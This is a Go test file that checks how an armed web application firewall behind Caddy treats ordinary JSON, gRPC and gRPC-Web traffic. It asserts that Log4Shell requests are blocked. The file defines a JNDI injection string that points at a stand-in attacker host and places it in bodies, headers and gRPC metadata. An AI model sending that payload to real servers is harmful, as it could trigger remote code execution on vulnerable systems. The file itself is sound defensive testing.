//go:build waf_real_caddy

// What an armed WAF does to ordinary traffic (#4053). See waf_real_caddy_test.go
// for how these are run.

package app

import (
	"context"
	"crypto/tls"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/health"
	healthpb "google.golang.org/grpc/health/grpc_health_v1"
	"google.golang.org/grpc/metadata"
	"google.golang.org/grpc/reflection"
	reflectionpb "google.golang.org/grpc/reflection/grpc_reflection_v1"
	"google.golang.org/grpc/status"
)

const jndi = "${jndi:ldap://attacker.example/a}"

type wireRequest struct {
	method, path, contentType, body string
	headers                         []string
}

func (r wireRequest) chunks(host string) []string {
	path := r.path
	if path == "" {
		path = "/"
	}
	head := r.method + " " + path + " HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\n"
	if r.contentType != "" {
		head += "Content-Type: " + r.contentType + "\r\n"
	}
	if r.body != "" || r.contentType != "" {
		head += "Content-Length: " + strconv.Itoa(len(r.body)) + "\r\n"
	}
	for _, h := range r.headers {
		head += h + "\r\n"
	}
	if !strings.Contains(strings.Join(r.headers, "\n"), "Connection:") {
		head += "Connection: close\r\n"
	}
	return []string{head + "\r\n" + r.body}
}

// armedTraffic asserts what an armed WAF must let through and must still block,
// then records what it does to other ordinary requests.
func armedTraffic(t *testing.T, c *realCaddy, hits *atomic.Int64) {
	t.Helper()
	const jsonBody = `{"name":"widget","quantity":3}`
	// One length-prefixed, uncompressed gRPC message.
	const grpcFrame = "\x00\x00\x00\x00\x04\x0a\x02hi"

	allowed := map[string]wireRequest{
		"JSON PUT":            {method: "PUT", contentType: "application/json", body: jsonBody},
		"JSON PATCH":          {method: "PATCH", contentType: "application/json", body: jsonBody},
		"DELETE":              {method: "DELETE"},
		"JSON DELETE":         {method: "DELETE", contentType: "application/json", body: jsonBody},
		"gRPC":                {method: "POST", contentType: "application/grpc", body: grpcFrame},
		"gRPC+proto":          {method: "POST", contentType: "application/grpc+proto", body: grpcFrame},
		"gRPC-Web":            {method: "POST", contentType: "application/grpc-web", body: grpcFrame},
		"gRPC-Web+proto":      {method: "POST", contentType: "application/grpc-web+proto", body: grpcFrame},
		"gRPC-Web text":       {method: "POST", contentType: "application/grpc-web-text", body: "AAAAAAQKAmhp"},
		"gRPC-Web text+proto": {method: "POST", contentType: "application/grpc-web-text+proto", body: "AAAAAAQKAmhp"},
	}
	for name, r := range allowed {
		expect(t, c, hits, "armed, "+name, r.chunks(wafWebHost), http.StatusOK, true)
	}

	// The widened policy is only the lists: the rules still apply.
	blocked := map[string]wireRequest{
		"Log4Shell in a JSON PUT body":  {method: "PUT", contentType: "application/json", body: `{"a":"` + jndi + `"}`},
		"Log4Shell in a JSON PATCH":     {method: "PATCH", contentType: "application/json", body: `{"a":"` + jndi + `"}`},
		"Log4Shell header on DELETE":    {method: "DELETE", headers: []string{"X-Api-Version: " + jndi}},
		"Log4Shell header on gRPC":      {method: "POST", contentType: "application/grpc", body: grpcFrame, headers: []string{"X-Api-Version: " + jndi}},
		"unlisted method (rule 911100)": {method: "PROPFIND"},
		"unlisted type (rule 920420)":   {method: "POST", contentType: "application/x-unlisted", body: "x"},
	}
	for name, r := range blocked {
		expect(t, c, hits, "armed, "+name, r.chunks(wafWebHost), http.StatusForbidden, false)
	}

	// Recorded, not asserted: other ordinary requests, and what is not seen.
	for _, r := range []struct {
		name string
		wireRequest
	}{
		{"JSON merge patch", wireRequest{method: "PATCH", contentType: "application/merge-patch+json", body: jsonBody}},
		{"JSON patch", wireRequest{method: "PATCH", contentType: "application/json-patch+json", body: `[]`}},
		{"JSON:API", wireRequest{method: "POST", contentType: "application/vnd.api+json", body: jsonBody}},
		{"CloudEvents", wireRequest{method: "POST", contentType: "application/cloudevents+json", body: jsonBody}},
		{"CSP report", wireRequest{method: "POST", contentType: "application/csp-report", body: jsonBody}},
		{"NDJSON", wireRequest{method: "POST", contentType: "application/x-ndjson", body: "{}\n"}},
		{"GraphQL", wireRequest{method: "POST", contentType: "application/graphql", body: "{ a }"}},
		{"plain text", wireRequest{method: "POST", contentType: "text/plain;charset=UTF-8", body: "hello"}},
		{"octet stream", wireRequest{method: "PUT", contentType: "application/octet-stream", body: "abc"}},
		{"protobuf", wireRequest{method: "POST", contentType: "application/x-protobuf", body: "\x0a\x02hi"}},
		{"Connect", wireRequest{method: "POST", contentType: "application/connect+proto", body: grpcFrame}},
		{"image upload", wireRequest{method: "PUT", contentType: "image/png", body: "\x89PNG"}},
		{"git smart HTTP", wireRequest{method: "POST", contentType: "application/x-git-upload-pack-request", body: "0000"}},
		{"PUT of a .conf path", wireRequest{method: "PUT", path: "/files/app.conf", contentType: "application/json", body: jsonBody}},
		{"method override header", wireRequest{method: "POST", contentType: "application/json", body: jsonBody, headers: []string{"X-HTTP-Method-Override: PUT"}}},
		{"gzip request body", wireRequest{method: "POST", contentType: "application/json", body: "\x1f\x8b", headers: []string{"Content-Encoding: gzip"}}},
		{"Log4Shell in a gRPC body", wireRequest{method: "POST", contentType: "application/grpc", body: jndi}},
		{"WebSocket upgrade", wireRequest{method: "GET", headers: []string{
			"Connection: Upgrade", "Upgrade: websocket", "Sec-WebSocket-Version: 13", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ=="}}},
	} {
		before := hits.Load()
		got := c.send(t, wafWebHost, r.chunks(wafWebHost))
		t.Logf("recorded, %s: status %d, reached backend %v", r.name, got, hits.Load() > before)
	}
}

// startGRPCServer is a cleartext HTTP/2 gRPC upstream with a unary and a
// server-streaming method (health) and a bidirectional one (reflection).
func startGRPCServer(t *testing.T) (ip string, port int) {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	s := grpc.NewServer()
	healthpb.RegisterHealthServer(s, health.NewServer())
	reflection.Register(s)
	go func() { _ = s.Serve(l) }()
	t.Cleanup(s.Stop)
	addr := l.Addr().(*net.TCPAddr)
	return addr.IP.String(), addr.Port
}

// armedGRPC runs real gRPC over TLS and HTTP/2 through the armed gRPC route.
func armedGRPC(t *testing.T, c *realCaddy) {
	t.Helper()
	conn, err := grpc.NewClient("passthrough:///"+c.tlsAddr,
		// The certificate comes from this process's own throwaway CA.
		grpc.WithTransportCredentials(credentials.NewTLS(&tls.Config{ServerName: wafRPCHost, InsecureSkipVerify: true})), //nolint:gosec
		grpc.WithAuthority(wafRPCHost))
	if err != nil {
		t.Fatalf("grpc client: %v", err)
	}
	t.Cleanup(func() { _ = conn.Close() })
	within := func(d time.Duration) context.Context {
		ctx, cancel := context.WithTimeout(context.Background(), d)
		t.Cleanup(cancel)
		return ctx
	}
	healthClient := healthpb.NewHealthClient(conn)

	resp, err := healthClient.Check(within(30*time.Second), &healthpb.HealthCheckRequest{}, grpc.WaitForReady(true))
	if err != nil || resp.Status != healthpb.HealthCheckResponse_SERVING {
		t.Errorf("armed, real gRPC unary call: %v, %v", resp, err)
	} else {
		t.Logf("armed, real gRPC unary call: %s", resp.Status)
	}

	_, err = healthClient.Check(metadata.AppendToOutgoingContext(within(10*time.Second), "x-api-version", jndi), &healthpb.HealthCheckRequest{})
	t.Logf("armed, real gRPC call with a Log4Shell header: %v", err)
	if status.Code(err) != codes.PermissionDenied {
		t.Errorf("armed, real gRPC call with a Log4Shell header: code %s, want PermissionDenied", status.Code(err))
	}

	watch, err := healthClient.Watch(within(10*time.Second), &healthpb.HealthCheckRequest{})
	if err != nil {
		t.Errorf("armed, real gRPC server stream: %v", err)
	} else if first, err := watch.Recv(); err != nil {
		t.Errorf("armed, real gRPC server stream: %v", err)
	} else {
		t.Logf("armed, real gRPC server stream: first message %s", first.Status)
	}

	// Recorded, not asserted: a bidirectional stream, which waits for a reply
	// while the request is still open.
	stream, err := reflectionpb.NewServerReflectionClient(conn).ServerReflectionInfo(within(10 * time.Second))
	if err != nil {
		t.Logf("recorded, real gRPC bidirectional stream: open: %v", err)
		return
	}
	err = stream.Send(&reflectionpb.ServerReflectionRequest{
		MessageRequest: &reflectionpb.ServerReflectionRequest_ListServices{},
	})
	if err == nil {
		_, err = stream.Recv()
	}
	t.Logf("recorded, real gRPC bidirectional stream, reply before the request closes: code %s (%v)", status.Code(err), err)
}
